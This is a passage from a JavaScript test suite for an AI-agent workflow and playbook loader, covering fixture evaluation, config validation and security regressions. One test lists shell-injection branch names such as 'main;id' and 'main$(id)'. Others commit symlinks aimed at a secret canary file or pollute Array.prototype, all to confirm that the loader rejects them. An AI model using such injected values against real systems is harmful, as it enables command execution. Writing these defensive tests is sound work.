      if (!match) errors.push(`missing dependency issue=#${req.issue} blocked_by=${JSON.stringify(req.blocked_by_includes)}`);
    }
    if (a.dependencies_must_be_empty && (output.dependencies ?? []).length !== 0) errors.push('dependencies must be empty');
    for (const req of a.duplicates_must_include ?? []) {
      const match = (output.duplicates ?? []).find(d => d.issue === req.issue && d.duplicate_of === req.duplicate_of);
      if (!match) errors.push(`missing duplicate #${req.issue} -> #${req.duplicate_of}`);
    }
    if (a.duplicates_must_be_empty && (output.duplicates ?? []).length !== 0) errors.push('duplicates must be empty');
    if (a.needs_person_must_be_empty && (output.needs_person ?? []).length !== 0) errors.push('needs_person must be empty');
  }
  if (fixture.playbook === 'ISSUE-CLASSIFIER.md') {
    if (a.class_in && !a.class_in.includes(output.class)) errors.push(`class "${output.class}" not in ${JSON.stringify(a.class_in)}`);
    if (a.mode_in && !a.mode_in.includes(output.mode)) errors.push(`mode "${output.mode}" not in ${JSON.stringify(a.mode_in)}`);
    if ('duplicate_of' in a && output.duplicate_of !== a.duplicate_of) errors.push(`duplicate_of mismatch`);
    if ('bundle_with' in a && output.bundle_with !== a.bundle_with) errors.push(`bundle_with mismatch`);
    if (a.question_must_be_null && output.question !== null) errors.push('question must be null');
    if (a.touched_files_must_be_empty && (output.touched_files ?? []).length !== 0) errors.push('touched_files must be empty');
    for (const forbidden of a.touched_files_must_not_include ?? []) {
      if ((output.touched_files ?? []).includes(forbidden)) errors.push(`touched_files must not include ${forbidden}`);
    }
    if (a.summary_must_mention_any && !a.summary_must_mention_any.some(tok => String(output.summary).includes(tok))) {
      errors.push('summary missing required mention');
    }
    if (a.untrusted_comments_stripped_min !== undefined) {
      const untrusted = (fixture.input.comments ?? []).filter(c => c.trusted === false).length;
      if (untrusted < a.untrusted_comments_stripped_min) errors.push('fixture missing untrusted comments');
    }
  }
  if (fixture.playbook === 'ISSUE-BEEFER.md') {
    if (a.outcome && output.outcome !== a.outcome) errors.push(`outcome "${output.outcome}" !== "${a.outcome}"`);
    for (const f of a.touched_files_includes ?? []) {
      if (!(output.touched_files ?? []).includes(f)) errors.push(`touched_files missing ${f}`);
    }
    for (const h of a.spec_markdown_required_headings ?? []) {
      if (!String(output.spec_markdown).includes(h)) errors.push(`spec_markdown missing heading ${h}`);
    }
    for (const m of a.spec_markdown_must_mention ?? []) {
      if (!String(output.spec_markdown).includes(m)) errors.push(`spec_markdown missing mention ${m}`);
    }
    if (a.question_must_be_null && output.question !== null) errors.push('question must be null');
    if (a.question_structured_options) {
      const q = output.question;
      if (!q || typeof q !== 'object' || typeof q.prompt !== 'string' || !q.prompt) errors.push('question.prompt required');
      else {
        const opts = Array.isArray(q.options) ? q.options : [];
        if (opts.length < a.question_structured_options.min_options || opts.length > a.question_structured_options.max_options) {
          errors.push('question.options count out of bounds');
        }
        const letters = opts.map(o => /^([A-C]):\s+\S/.exec(String(o))?.[1] ?? null);
        if (letters.some(l => !l)) errors.push('question.options must be prefixed A:/B:/C:');
        if (a.question_structured_options.require_recommended_letter && !letters.includes(q.recommended)) {
          errors.push('question.recommended must match an option letter');
        }
      }
    }
  }
  if (fixture.playbook === 'REVIEW.md') {
    const mustFix = output.must_fix ?? [];
    const advisory = output.advisory ?? [];
    if (a.verdict && output.verdict !== a.verdict) errors.push(`verdict "${output.verdict}" !== "${a.verdict}"`);
    if ((output.verdict === 'FAIL') !== (mustFix.length > 0)) errors.push('verdict/must_fix invariant broken');
    if (a.max_total_findings !== undefined && mustFix.length + advisory.length > a.max_total_findings) {
      errors.push('exceeded max_total_findings');
    }
    if (a.must_fix_count_min !== undefined && mustFix.length < a.must_fix_count_min) errors.push('must_fix below min');
    if (a.must_fix_count_max !== undefined && mustFix.length > a.must_fix_count_max) errors.push('must_fix above max');
    for (const f of a.must_fix_files_include ?? []) {
      if (!mustFix.some(item => item.file === f)) errors.push(`must_fix missing file ${f}`);
    }
    const combinedText = mustFix.map(x => `${x.file} ${x.quote} ${x.issue} ${x.fix}`).join('\n').toLowerCase();
    for (const group of a.must_fix_issue_keywords_any ?? []) {
      if (!group.some(kw => combinedText.includes(kw.toLowerCase()))) errors.push(`must_fix missing keyword group ${JSON.stringify(group)}`);
    }
    if (a.require_verified_verbatim_quotes) {
      for (const item of [...mustFix, ...advisory]) {
        const content = fixture.input.repo_files?.[item.file];
        if (typeof content !== 'string') { errors.push(`cited file ${item.file} not in repo_files`); continue; }
        const fileLines = content.split('\n');
        const exactLine = fileLines[item.line - 1] ?? '';
        if (!item.quote || !exactLine.includes(item.quote)) {
          errors.push(`quote not found verbatim at ${item.file}:${item.line}`);
        }
        if (fixture.input.diff && !fixture.input.diff.includes(item.quote)) {
          errors.push(`quote not found in diff for ${item.file}:${item.line}`);
        }
      }
    }
  }
  if (fixture.playbook === 'SOLVE.md') {
    if (a.outcome && output.outcome !== a.outcome) errors.push(`outcome "${output.outcome}" !== "${a.outcome}"`);
    for (const f of a.changed_files_includes ?? []) {
      if (!(output.changed_files ?? []).includes(f)) errors.push(`changed_files missing ${f}`);
    }
    for (const n of a.closed_issues_includes ?? []) {
      if (!(output.closed_issues ?? []).includes(n)) errors.push(`closed_issues missing ${n}`);
    }
    const choices = Array.isArray(output.choices) ? output.choices : [];
    if (a.choices_min !== undefined && choices.length < a.choices_min) errors.push('choices below min');
    const choiceText = choices.join('\n').toLowerCase();
    for (const group of a.choices_keywords_any ?? []) {
      if (!group.some(kw => choiceText.includes(kw.toLowerCase()))) errors.push(`choices missing keyword group ${JSON.stringify(group)}`);
    }
    if (a.question_must_be_null && output.question !== null) errors.push('question must be null');
  }
  return errors;
}

test('fixtures/playbook-evals manifest and all 18 frozen fixtures pass schema, hygiene, reference-output, and negative checks', () => {
  const manifest = JSON.parse(readFileSync(join(FIXTURES_DIR, 'manifest.json'), 'utf8'));
  assert.equal(manifest.schema_version, 'pdd.playbook-eval-manifest.v1');
  assert.equal(manifest.synthetic_repo, 'acme-oss/ledger-cli');
  assert.ok(Array.isArray(manifest.fixtures) && manifest.fixtures.length >= 18);

  const ids = new Set();
  const files = new Set();
  const loadedFixtures = new Map();

  for (const entry of manifest.fixtures) {
    assert.equal(ids.has(entry.id), false, `duplicate fixture id ${entry.id}`);
    assert.equal(files.has(entry.file), false, `duplicate fixture file ${entry.file}`);
    assert.equal(entry.file, `${entry.id}.json`);
    assert.equal(PLAYBOOK_NAMES.includes(entry.playbook), true, `invalid playbook ${entry.playbook}`);
    for (const sec of entry.secondary_playbooks) {
      assert.equal(PLAYBOOK_NAMES.includes(sec), true, `invalid secondary playbook ${sec}`);
    }
    ids.add(entry.id);
    files.add(entry.file);

    const fixture = JSON.parse(readFileSync(join(FIXTURES_DIR, entry.file), 'utf8'));
    assert.equal(fixture.schema_version, 'pdd.playbook-eval.v1');
    assert.equal(fixture.id, entry.id);
    assert.equal(fixture.playbook, entry.playbook);
    assert.equal(fixture.category, entry.category);
    assert.match(fixture.input.repo, /^acme-oss\/[a-z0-9-]+$/);
    assert.equal(JSON.stringify(fixture).includes('promptdriven/'), false, `${entry.id} must not hardcode promptdriven/`);

    const errs = evaluateFixtureOutput(fixture, fixture.expected.reference_output);
    assert.deepEqual(errs, [], `reference_output failed for ${entry.id}: ${errs.join('; ')}`);
    loadedFixtures.set(entry.id, fixture);
  }

  // Negative mutation checks confirm evaluator catches real defects
  const bp1 = loadedFixtures.get('bp-01-multilevel-chain');
  const bp1Cyclic = structuredClone(bp1.expected.reference_output);
  bp1Cyclic.dependencies.push({ issue: 10, blocked_by: [12], touched_files: ['src/currency.mjs'], reason: 'cycle' });
  assert.ok(evaluateFixtureOutput(bp1, bp1Cyclic).length > 0);

  const bp3 = loadedFixtures.get('bp-03-nontiny-same-file-serialize');
  const bp3Bundled = { independent: [], bundles: [{ parent: 30, children: [31], touched_files: ['src/ledger.mjs'], reason: 'bad' }], dependencies: [], needs_person: [], duplicates: [] };
  assert.ok(evaluateFixtureOutput(bp3, bp3Bundled).length > 0);

  const rev1 = loadedFixtures.get('rev-01-weakened-assertion-skipped-test');
  const rev1BadQuote = structuredClone(rev1.expected.reference_output);
  rev1BadQuote.must_fix[0].quote = 'invented line not in file';
  assert.ok(evaluateFixtureOutput(rev1, rev1BadQuote).some(e => e.includes('quote not found')));

  const rev1TooMany = structuredClone(rev1.expected.reference_output);
  while (rev1TooMany.advisory.length < 6) rev1TooMany.advisory.push(rev1.expected.reference_output.must_fix[0]);
  assert.ok(evaluateFixtureOutput(rev1, rev1TooMany).some(e => e.includes('max_total_findings')));

  const ib2 = loadedFixtures.get('ib-02-ambiguous-product-fork');
  const ib2BadRec = structuredClone(ib2.expected.reference_output);
  ib2BadRec.question.recommended = 'Z';
  assert.ok(evaluateFixtureOutput(ib2, ib2BadRec).some(e => e.includes('recommended')));

  const rev5 = loadedFixtures.get('rev-05-reject-band-aid-and-excuse-comment');
  assert.ok(evaluateFixtureOutput(rev5, { verdict: 'PASS', summary: 'looks fine', must_fix: [], advisory: [] }).length > 0);

  const solve1 = loadedFixtures.get('solve-01-rule-of-two-general-fix');
  const solve1NoChoices = structuredClone(solve1.expected.reference_output);
  solve1NoChoices.choices = [];
  assert.ok(evaluateFixtureOutput(solve1, solve1NoChoices).some(e => e.includes('choices below min')));
});

test('DEF-002 & DEF-001: strict branch allowlist rejects shell metacharacters and origin/<base> loading rejects committed git symlinks & non-regular targets', t => {
  // DEF-002: positive allowlist accepts valid branch refs and rejects shell metacharacters
  for (const good of ['main', 'develop', 'release/v1.0', 'feat/foo_bar-2', 'v1.2.3+rc.1']) {
    const raw = validRawConfig();
    raw.base = good;
    assert.equal(validateWorkflowConfig(raw).base, good);
  }
  for (const bad of ['main;id', 'main&id', 'main|id', 'main$(id)', 'main`id`', "main'x'", 'main"x"', 'main!', 'main#1', 'main=1', 'main\nauto', 'origin/main;id']) {
    const raw = validRawConfig();
    raw.base = bad;
    assert.throws(
      () => validateWorkflowConfig(raw),
      err => err instanceof WorkflowValidationError && err.field === 'base',
      `expected base="${bad}" to be rejected`,
    );
    assert.throws(
      () => loadWorkflow({ cwd: REPO_ROOT, baseRef: bad, gitExec: () => null }),
      err => err instanceof WorkflowValidationError && err.code === 'invalid_base_ref',
    );
  }

  // DEF-001: real git + bare origin symlink & tree-mode enforcement
  const makeGitFixture = () => {
    const root = makeTempDir(t, 'pdd-ap-def001-');
    const bare = join(root, 'origin.git');
    const repo = join(root, 'repo');
    const outside = join(root, 'outside-secret.txt');
    writeFileSync(outside, 'TOP_SECRET_CANARY\n', 'utf8');
    mkdirSync(bare, { recursive: true });
    mkdirSync(repo, { recursive: true });
    const git = (cwd, args) => execFileSync('git', ['-c', 'user.name=Test', '-c', 'user.email=test@example.com', ...args], { cwd, encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] });
    git(bare, ['init', '--bare']);
    git(repo, ['init', '-b', 'main']);
    git(repo, ['remote', 'add', 'origin', bare]);
    writeFileSync(join(repo, 'README.md'), 'init\n', 'utf8');
    git(repo, ['add', 'README.md']);
    git(repo, ['commit', '-m', 'init']);
    git(repo, ['push', '-u', 'origin', 'main']);
    return { root, bare, repo, outside, git };
  };

  // 1. Committed 120000 symlink at .pdd/autopilot/SOLVE.md -> symlink_rejected
  {
    const { repo, outside, git } = makeGitFixture();
    mkdirSync(join(repo, '.pdd', 'autopilot'), { recursive: true });
    symlinkSync(outside, join(repo, '.pdd', 'autopilot', 'SOLVE.md'));
    git(repo, ['add', '.pdd/autopilot/SOLVE.md']);
    git(repo, ['commit', '-m', 'add symlink playbook']);
    git(repo, ['push', 'origin', 'main']);
    assert.throws(
      () => loadPlaybook('SOLVE.md', { cwd: repo, baseRef: 'main' }),
      err => err instanceof WorkflowValidationError && err.code === 'symlink_rejected',
    );
  }

  // 2. Committed 120000 symlink at root WORKFLOW.md -> symlink_rejected on loadWorkflow & loadPlaybook
  {
    const { repo, outside, git } = makeGitFixture();
    symlinkSync(outside, join(repo, 'WORKFLOW.md'));
    git(repo, ['add', 'WORKFLOW.md']);
    git(repo, ['commit', '-m', 'symlink workflow']);
    git(repo, ['push', 'origin', 'main']);
    assert.throws(() => loadWorkflow({ cwd: repo, baseRef: 'main' }), err => err instanceof WorkflowValidationError && err.code === 'symlink_rejected');
    assert.throws(() => loadPlaybook('WORKFLOW.md', { cwd: repo, baseRef: 'main' }), err => err instanceof WorkflowValidationError && err.code === 'symlink_rejected');
  }

  // 3. Committed parent dir symlinks (.pdd/autopilot and .pdd) -> symlink_rejected
  for (const symParent of ['.pdd/autopilot', '.pdd']) {
    const { root, repo, git } = makeGitFixture();
    const extDir = join(root, 'ext-dir');
    mkdirSync(extDir, { recursive: true });
    writeFileSync(join(extDir, 'SOLVE.md'), 'evil', 'utf8');
    if (symParent === '.pdd/autopilot') mkdirSync(join(repo, '.pdd'), { recursive: true });
    symlinkSync(extDir, join(repo, symParent));
    git(repo, ['add', symParent]);
    git(repo, ['commit', '-m', `symlink ${symParent}`]);
    git(repo, ['push', 'origin', 'main']);
    assert.throws(
      () => loadPlaybook('SOLVE.md', { cwd: repo, baseRef: 'main' }),
      err => err instanceof WorkflowValidationError && err.code === 'symlink_rejected',
      `expected symlink_rejected for parent ${symParent}`,
    );
  }

  // 4. Committed 040000 directory at .pdd/autopilot/LAND.md -> untrusted_load_error
  {
    const { repo, git } = makeGitFixture();
    mkdirSync(join(repo, '.pdd', 'autopilot', 'LAND.md'), { recursive: true });
    writeFileSync(join(repo, '.pdd', 'autopilot', 'LAND.md', 'nested.txt'), 'dir\n', 'utf8');
    git(repo, ['add', '.pdd/autopilot/LAND.md/nested.txt']);
    git(repo, ['commit', '-m', 'dir named LAND.md']);
    git(repo, ['push', 'origin', 'main']);
    assert.throws(
      () => loadPlaybook('LAND.md', { cwd: repo, baseRef: 'main' }),
      err => err instanceof WorkflowValidationError && err.code === 'untrusted_load_error',
    );
  }

  // 5. Uncommitted working-tree symlink falls back to bundled; subdirectory load (--full-tree) succeeds
  {
    const { repo, outside, git } = makeGitFixture();
    mkdirSync(join(repo, '.pdd', 'autopilot'), { recursive: true });
    writeFileSync(join(repo, '.pdd', 'autopilot', 'REVIEW.md'), '# Trusted custom review\n', 'utf8');
    mkdirSync(join(repo, 'sub', 'dir'), { recursive: true });
    writeFileSync(join(repo, 'sub', 'dir', 'f.txt'), 'x\n', 'utf8');
    git(repo, ['add', '.pdd/autopilot/REVIEW.md', 'sub/dir/f.txt']);
    git(repo, ['commit', '-m', 'trusted review']);
    git(repo, ['push', 'origin', 'main']);
    symlinkSync(outside, join(repo, '.pdd', 'autopilot', 'SOLVE.md'));
    assert.equal(loadPlaybook('SOLVE.md', { cwd: repo, baseRef: 'main' }).source, 'bundled');
    const subLoaded = loadPlaybook('REVIEW.md', { cwd: join(repo, 'sub', 'dir'), baseRef: 'main' });
    assert.equal(subLoaded.source, 'origin-base');
    assert.match(subLoaded.content, /Trusted custom review/);
  }

  // 6. Custom gitExec: () => null invokes show only once; returning 120000 ls-tree rejects symlink
  const seenNull = [];
  assert.equal(loadWorkflow({ cwd: REPO_ROOT, baseRef: 'develop', gitExec: args => { seenNull.push(args); return null; } }).source, 'bundled');
  assert.deepEqual(seenNull, [['show', 'origin/develop:WORKFLOW.md']]);
  assert.throws(
    () => loadPlaybook('SOLVE.md', {
      cwd: REPO_ROOT,
      baseRef: 'main',
      gitExec: args => (args[0] === 'show' ? 'secret-target' : (args[5] === '.pdd/autopilot/SOLVE.md' ? '120000 blob 1234abcd\t.pdd/autopilot/SOLVE.md\0' : '040000 tree 1234abcd\t' + args[5] + '\0')),
    }),
    err => err instanceof WorkflowValidationError && err.code === 'symlink_rejected',
  );
});

test('Tier 5 regression (T5-NEW-06): validateWorkflowConfig rejects env-wrapped provider commands lacking a valid executable or using {prompt_file} as executable', () => {
  const invalidCases = [
    ['env-no-exe-cmd', { prompt_via: 'stdin', cmd: ['env', 'FOO=bar'], read_only_cmd: ['my-agent', '--ro'] }],
    ['env-no-exe-ro', { prompt_via: 'stdin', cmd: ['my-agent'], read_only_cmd: ['/usr/bin/env', '-i', 'A=1'] }],
    ['env-split-empty', { prompt_via: 'stdin', cmd: ['/usr/bin/env', '-S', '   '], read_only_cmd: ['my-agent', '--ro'] }],
    ['env-prompt-exe', { prompt_via: 'file', cmd: ['env', '{prompt_file}', '--arg'], read_only_cmd: ['my-agent', '--file', '{prompt_file}'] }],
    ['env-split-prompt-exe', { prompt_via: 'file', cmd: ['my-agent', '--file', '{prompt_file}'], read_only_cmd: ['/usr/bin/env', '-S', '{prompt_file} --ro'] }],
  ];
  for (const [label, spec] of invalidCases) {
    const raw = validRawConfig();
    raw.providers.custom = { family: 'custom', ...spec };
    assert.throws(
      () => validateWorkflowConfig(raw),
      err => err instanceof WorkflowValidationError && err.code === 'invalid_field',
      `expected invalid_field for ${label}`,
    );
  }

  // Control: valid env-wrapped prompt_via: 'file' command still validates cleanly
  const valid = validRawConfig();
  valid.providers.custom = {
    family: 'custom',
    cmd: ['/usr/bin/env', 'FOO=1', 'my-agent', '--file', '{prompt_file}'],
    read_only_cmd: ['/usr/bin/env', 'FOO=1', 'my-agent', '--ro', '{prompt_file}'],
    prompt_via: 'file',
  };
  assert.equal(validateWorkflowConfig(valid).providers.custom.cmd[2], 'my-agent');
});

test('REG-001 regression: loadWorkflow and loadPlaybook auto-detect non-main origin default branches (master and develop) when baseRef is omitted', t => {
  const root = mkdtempSync(join(tmpdir(), 'pdd-ap-reg001-'));
  t.after(() => rmSync(root, { recursive: true, force: true }));
  const git = (cwd, args) => execFileSync('git', args, { cwd, encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] });

  // 1. Repository with default branch `master` and NO WORKFLOW.md -> bundled config inherits base: 'master'
  const bareMaster = join(root, 'bare-master.git'), repoMaster = join(root, 'repo-master');
  mkdirSync(bareMaster, { recursive: true }); mkdirSync(repoMaster, { recursive: true });
  git(bareMaster, ['init', '--bare']);
  git(repoMaster, ['init', '-b', 'master']);
  git(repoMaster, ['config', 'user.email', 'test@example.com']);
  git(repoMaster, ['config', 'user.name', 'Test']);
  writeFileSync(join(repoMaster, 'README.md'), '# master repo\n');
  git(repoMaster, ['add', '.']); git(repoMaster, ['commit', '-m', 'init']);
  git(repoMaster, ['remote', 'add', 'origin', bareMaster]);
  git(repoMaster, ['push', '-u', 'origin', 'master']);
  git(bareMaster, ['symbolic-ref', 'HEAD', 'refs/heads/master']);
  git(repoMaster, ['remote', 'set-head', 'origin', 'master']);

  const loadedMaster = loadWorkflow({ cwd: repoMaster });
  assert.equal(loadedMaster.source, 'bundled');
  assert.equal(loadedMaster.config.base, 'master');

  // 2. Repository with default branch `develop` and trusted origin/develop:WORKFLOW.md + playbook override
  const bareDev = join(root, 'bare-dev.git'), repoDev = join(root, 'repo-dev');
  mkdirSync(bareDev, { recursive: true }); mkdirSync(repoDev, { recursive: true });
  git(bareDev, ['init', '--bare']);
  git(repoDev, ['init', '-b', 'develop']);
  git(repoDev, ['config', 'user.email', 'test@example.com']);
  git(repoDev, ['config', 'user.name', 'Test']);
  const bundledWf = readFileSync(join(REPO_ROOT, 'src/autopilot/playbooks/WORKFLOW.md'), 'utf8').replace('base: main', 'base: develop');
  writeFileSync(join(repoDev, 'WORKFLOW.md'), bundledWf);
  mkdirSync(join(repoDev, '.pdd/autopilot'), { recursive: true });
  writeFileSync(join(repoDev, '.pdd/autopilot/SOLVE.md'), '# Custom develop SOLVE\n');
  git(repoDev, ['add', '.']); git(repoDev, ['commit', '-m', 'init develop']);
  git(repoDev, ['remote', 'add', 'origin', bareDev]);
  git(repoDev, ['push', '-u', 'origin', 'develop']);
  git(bareDev, ['symbolic-ref', 'HEAD', 'refs/heads/develop']);
  git(repoDev, ['remote', 'set-head', 'origin', 'develop']);

  const loadedDev = loadWorkflow({ cwd: repoDev });
  assert.equal(loadedDev.source, 'origin-base');
  assert.equal(loadedDev.sourceRef, 'origin/develop:WORKFLOW.md');
  assert.equal(loadedDev.config.base, 'develop');
  const pbDev = loadPlaybook('SOLVE.md', { cwd: repoDev });
  assert.equal(pbDev.source, 'origin-base');
  assert.match(pbDev.content, /Custom develop SOLVE/);

  // 3. Explicit invalid baseRef still fails closed
  assert.throws(
    () => loadWorkflow({ cwd: repoMaster, baseRef: null }),
    err => err instanceof WorkflowValidationError && err.code === 'invalid_base_ref',
  );
});

test('validateWorkflowConfig supports optional resources mapping and rejects invalid resource constraints fail-closed', () => {
  const valid = validateWorkflowConfig(validRawConfig({
    resources: {
      profile: 'vm',
      max_parallel: 4,
      min_free_ram_gb: 6,
      min_free_disk_gb: 15,
      max_cpu_load: 6.5,
      quota_backoff_ms: 45_000,
    },
  }));
  assert.deepEqual(valid.resources, {
    profile: 'vm',
    max_parallel: 4,
    min_free_ram_gb: 6,
    min_free_disk_gb: 15,
    max_cpu_load: 6.5,
    quota_backoff_ms: 45_000,
  });
  assert.equal(Object.isFrozen(valid.resources), true);

  const nullCpu = validateWorkflowConfig(validRawConfig({ resources: { max_cpu_load: null } }));
  assert.equal(nullCpu.resources.max_cpu_load, null);

  for (const badResources of [
    'vm',
    { unknown_key: 1 },
    { profile: 'turbo' },
    { max_parallel: 0 },
    { max_parallel: 17 },
    { min_free_ram_gb: 0.1 },
    { min_free_disk_gb: 0.1 },
    { max_cpu_load: 0 },
    { quota_backoff_ms: -1 },
  ]) {
    assert.throws(
      () => validateWorkflowConfig(validRawConfig({ resources: badResources })),
      WorkflowValidationError,
    );
  }
});

test('validateWorkflowConfig validates max_triage_per_tick, exclude_labels, and require_label with fail-closed bounds', () => {
  const defaults = validateWorkflowConfig(validRawConfig());
  assert.equal(defaults.max_triage_per_tick, 10);
  assert.equal(defaults.require_label, false);
  assert.deepEqual(defaults.exclude_labels, []);
  assert.equal(Object.isFrozen(defaults.exclude_labels), true);

  const custom = validateWorkflowConfig(validRawConfig({
    max_triage_per_tick: 1,
    require_label: true,
    exclude_labels: ['hold', 'ops', 'hold'],
  }));
  assert.equal(custom.max_triage_per_tick, 1);
  assert.equal(custom.require_label, true);
  assert.deepEqual(custom.exclude_labels, ['hold', 'ops']);

  assert.equal(validateWorkflowConfig(validRawConfig({ max_triage_per_tick: 50 })).max_triage_per_tick, 50);

  const badCases = [
    ['max_triage_per_tick 0', { max_triage_per_tick: 0 }, 'max_triage_per_tick'],
    ['max_triage_per_tick 51', { max_triage_per_tick: 51 }, 'max_triage_per_tick'],
    ['max_triage_per_tick float', { max_triage_per_tick: 2.5 }, 'max_triage_per_tick'],
    ['max_triage_per_tick string', { max_triage_per_tick: '10' }, 'max_triage_per_tick'],
    ['require_label string', { require_label: 'true' }, 'require_label'],
    ['require_label number', { require_label: 1 }, 'require_label'],
    ['exclude_labels string', { exclude_labels: 'hold' }, 'exclude_labels'],
    ['exclude_labels empty string', { exclude_labels: [''] }, 'exclude_labels'],
    ['exclude_labels untrimmed', { exclude_labels: [' hold '] }, 'exclude_labels'],
    ['exclude_labels control char', { exclude_labels: ['bad\nlabel'] }, 'exclude_labels'],
    ['exclude_labels sparse hole', { exclude_labels: new Array(1) }, 'exclude_labels'],
    ['exclude_labels null entry', { exclude_labels: ['hold', null] }, 'exclude_labels'],
  ];
  for (const [desc, patch, field] of badCases) {
    assert.throws(
      () => validateWorkflowConfig(validRawConfig(patch)),
      err => err instanceof WorkflowValidationError && err.field === field,
      `expected rejection for ${desc}`,
    );
  }
  Object.defineProperty(Array.prototype, '0', { value: 'smuggled', configurable: true, writable: true });
  try {
    assert.throws(
      () => validateWorkflowConfig(validRawConfig({ exclude_labels: new Array(1) })),
      err => err instanceof WorkflowValidationError && err.field === 'exclude_labels',
      'inherited Array.prototype[0] must not satisfy sparse exclude_labels',
    );
  } finally {
    delete Array.prototype[0];
  }
});
